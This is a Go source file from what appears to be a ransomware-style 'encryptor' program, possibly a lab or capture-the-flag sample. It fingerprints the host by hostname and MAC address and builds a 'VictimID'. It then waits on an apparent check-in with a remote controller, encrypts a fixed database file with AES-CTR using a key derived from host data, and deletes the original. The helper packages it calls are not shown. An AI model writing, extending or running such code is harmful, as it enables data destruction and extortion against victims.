package encryptor

import (
	"context"
	"os"

	"encryptor/internal/checkin"
	"encryptor/internal/cryptoutil"
	"encryptor/internal/system"
)

const targetFile = "C:\\ProgramData\\TopSecret\\database.db"

func Run() {
	hostname, err := system.Hostname()
	if err != nil {
		panic(err)
	}
	mac, err := system.PrimaryMACAddress()
	if err != nil {
		panic(err)
	}

	stamp, err := checkin.Await(context.Background(), checkin.VictimID(hostname, mac), hostname)
	if err != nil {
		os.Exit(0)
	}

	plaintext, err := os.ReadFile(targetFile)
	if err != nil {
		panic(err)
	}
	key, nonce := cryptoutil.KeyAndNonce(hostname, mac, stamp)
	ciphertext, err := cryptoutil.EncryptAESCTR(plaintext, key, nonce)
	if err != nil {
		panic(err)
	}
	if err := os.WriteFile(targetFile+".enc", ciphertext, 0o600); err != nil {
		panic(err)
	}
	if err := os.Remove(targetFile); err != nil {
		panic(err)
	}
}
